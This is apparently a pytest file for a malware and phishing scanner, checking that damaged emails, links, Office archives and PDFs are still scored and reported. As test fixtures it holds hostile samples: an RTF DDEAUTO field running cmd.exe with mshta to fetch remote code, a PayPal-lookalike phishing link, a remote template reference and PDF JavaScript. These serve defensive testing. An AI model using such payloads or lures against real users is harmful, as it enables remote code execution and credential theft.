"""Files made to trip one part of the scanner still get an answer, and what was found up to then is kept."""
import json, sys
from pathlib import Path
import pytest
sys.path.insert(0, str(Path(__file__).parent.parent))
import insight, lab, links, malpeel, sigma, virtual

LINK = '<a href="http://203.0.113.9/login">https://www.paypal.com/signin</a>'
BAD = b'{\\rtf1{\\field{\\*\\fldinst {DDEAUTO c:\\\\\\\\windows\\\\\\\\system32\\\\\\\\cmd.exe "/k mshta http://203.0.113.9/a"}}}}'


def mail(kind="text/html", body=LINK, more=""):
    return f'From: "PayPal" <a@paypa1-help.com>\r\nTo: b@c.example\r\nSubject: x\r\n{more}MIME-Version: 1.0\r\nContent-Type: {kind}\r\n\r\n{body}'.encode()


@pytest.mark.parametrize("data", [
    mail(), mail('text/html; charset="x-nope"'), mail("text/html; charset=idna", LINK + "\u00e9"), mail("text/html; charset=undefined"), mail(body=LINK + '<a href="https://x.example/?url=https://[">x</a>'),
    mail(body=LINK + '<a href="https://x.example:99999/">x</a>'), mail(body=LINK.replace('"', "")), mail(more="Date: =?utf-8?b?///?=\r\n"), mail('multipart/mixed; boundary="a"', "--a\r\nContent-Type: text/html\r\n\r\n" + LINK), mail().replace(b'"PayPal"', b"=?x-bad?q?PayPal?=")])
def test_a_broken_mail_does_not_hide_the_trick(data):
    r = malpeel.analyze(data, "a.eml")
    assert r["score"] >= 60 and any("A link says www.paypal.com" in w["reason"] for w in r["why"]), r["facts"]


@pytest.mark.parametrize("u", ["https://x.example/?url=https://[", "http://[::1", "http://a\u2100b.com", "http://x.com:99999", "//", "http://%", "http://xn--a.com/", "http://" + "a." * 3000 + "com", "", "http://\0"])
def test_no_link_can_stop_the_link_check(u):
    assert "verdict" in links.check(u)


def test_a_broken_link_in_any_file_does_not_stop_the_scan():
    for d in (b"see https://x.example/?url=https://[ now", b"MZ" + bytes(300) + b"https://x.example/?next=https://[ "):
        assert "stopped" not in malpeel.analyze(d, "a.bin")["label"]


@pytest.mark.parametrize("part,name", [(virtual, "connections"), (insight, "forecast"), (insight, "attack"), (malpeel, "find_iocs"), (malpeel, "run_yara"), (insight, "peel")])
def test_any_failing_part_leaves_an_answer(monkeypatch, part, name):
    real, size = getattr(part, name), []

    def fails(*a, **k):
        if len(size) and size[0]: raise ZeroDivisionError("made to fail")
        return real(*a, **k)
    whole = malpeel.take_apart

    def watch(data, *a):
        size[:] = [bool(data)]
        return whole(data, *a)
    monkeypatch.setattr(malpeel, "take_apart", watch)
    monkeypatch.setattr(part, name, fails)
    r = malpeel.analyze(BAD, "a.rtf")
    assert r["verdict"] != "NOTHING OBVIOUS" and r["missed"] and r["size"] == len(BAD)
    lab.attach(r)
    assert json.dumps(r) and malpeel.to_text(r) and insight.report(r) and insight.tldr(r) and insight.iocs_csv(r)
    if name in ("connections", "forecast", "attack"): assert r["score"] >= 60, "what was already found must be kept"


def damaged():
    from test_papers import pack, REL
    import struct
    good = pack({"word/document.xml": "<w:document/>", "word/_rels/settings.xml.rels": REL % ("attachedTemplate", "http://203.0.113.9/a.dotm")})
    end, first = good.rfind(b"PK\5\6"), good.find(b"PK\1\2")
    name = bytearray(good)
    name[first + 8:first + 10], name[first + 46] = struct.pack("<H", 0x800), 0xFF
    return {"no end record": good[:end], "no list": good[:first], "broken list": good.replace(b"PK\1\2", b"PK\1\7"), "broken name": bytes(name), "false address": good[:end + 16] + b"\xff\xff\xff\x7f" + good[end + 20:], "false count": good[:end + 8] + b"\xff" * 4 + good[end + 12:]}


@pytest.mark.parametrize("how", ["no end record", "no list", "broken list", "broken name", "false address", "false count"])
def test_a_word_file_damaged_on_purpose_is_repaired_and_read(how):
    import hashlib
    d = damaged()[how]
    r = malpeel.analyze(d, "a.docx")
    assert r["score"] >= 60 and r["sha256"] == hashlib.sha256(d).hexdigest() and r["size"] == len(d), r["why"]


def test_healthy_archives_are_left_alone():
    import formats
    from test_papers import pack
    assert formats.repaired(pack({"a.txt": "hello", "b/c.txt": "x" * 5000})) is None and formats.repaired(b"hello PK") is None
    assert malpeel.analyze(pack({"a.txt": "hello" * 50})[:-30], "a.zip")["verdict"] == "NOT FULLY CHECKED", "a download that was cut off is not an attack"


@pytest.mark.parametrize("more", [b"<</Length " + b"9" * 6000 + b">>stream\nx\nendstream", b"<</Type/ObjStm/First " + b"9" * 6000 + b"/N 1>>stream\n5 0 x\nendstream", b"<</EF<</F " + b"9" * 6000 + b" 0 R>>>>"])
def test_an_absurd_number_does_not_stop_the_pdf_reader(more):
    from test_papers import pdf, OPEN, ESC
    r = malpeel.analyze(pdf(OPEN, b"<</S/JavaScript/JS(%s)>>" % ESC, more), "a.pdf")
    assert r["score"] >= 60 and not any("Could not" in f[0] for f in r["facts"])
